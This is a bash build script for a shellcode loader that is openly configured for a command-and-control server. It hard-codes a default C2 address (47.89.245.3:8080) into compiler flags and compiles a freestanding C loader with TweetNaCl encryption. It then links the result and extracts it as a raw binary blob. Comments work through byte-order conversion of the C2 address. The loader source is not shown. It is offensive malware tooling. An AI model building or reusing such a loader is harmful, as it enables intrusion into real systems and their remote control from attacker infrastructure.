#!/bin/bash
set -e

# Default Configuration
DEFAULT_IP="47.89.245.3"
DEFAULT_PORT="8080"

IP=${1:-$DEFAULT_IP}
PORT=${2:-$DEFAULT_PORT}

echo "[*] Configuring Loader for C2: $IP:$PORT"

# Calculate C definition values
# IP must be Little Endian integer (network byte order is Big Endian, but we want the raw integer value as it appears in memory on LE machine?)
# Wait, sin_addr is usually network byte order.
# 47.89.245.3 => 0x2F 0x59 0xF5 0x03
# On LE machine, int is 0x03F5592F.
# inet_addr("47.89.245.3") returns 0x03F5592F (on LE machine).
# So we need the integer value of inet_addr.

C2_DEFINES=$(python3 -c "
import socket, struct
try:
    # IP: inet_aton gives bytes (network order). Unpack as <I (little endian unsigned int) gives the integer value.
    # Wait. If I have bytes b'\x2f\x59\xf5\x03'.
    # On LE machine: 0x03F5592F.
    # On BE machine: 0x2F59F503.
    # Code uses 'unsigned int sin_addr'.
    # If I do 'addr.sin_addr = 0x03F5592F', on LE it writes 2F 59 F5 03. Which is correct for network.
    # So we need to provide the integer 0x03F5592F.
    ip_int = struct.unpack('<I', socket.inet_aton('$IP'))[0]

    # Port: htons(8080) -> 0x901F (36895).
    # This value 0x901F must be assigned to short.
    port_int = socket.htons(int('$PORT'))

    print(f'-DC2_IP={hex(ip_int)} -DC2_PORT={hex(port_int)}')
except Exception as e:
    print('ERROR')
")

if [ "$C2_DEFINES" == "ERROR" ]; then
    echo "[!] Error parsing IP/Port."
    exit 1
fi

echo "[*] Compiler Flags: $C2_DEFINES"

echo "[*] Compiling TweetNaCl (Freestanding)..."
gcc -fPIC -nostdlib -fno-stack-protector -fno-asynchronous-unwind-tables -I../../lib -c ../../lib/tweetnacl.c -o tweetnacl.o

echo "[*] Compiling Loader Shellcode..."
gcc -fPIC -nostdlib -fno-stack-protector -fno-asynchronous-unwind-tables $C2_DEFINES -Isrc -I../../lib -c src/loader.c -o loader.o

echo "[*] Linking Shellcode..."
ld -T shellcode.ld loader.o tweetnacl.o -o loader.elf

echo "[*] Extracting Binary Blob..."
objcopy -O binary loader.elf loader.bin

echo "[+] Build Complete: loader.bin"
ls -lh loader.bin

# Cleanup
rm loader.o tweetnacl.o loader.elf
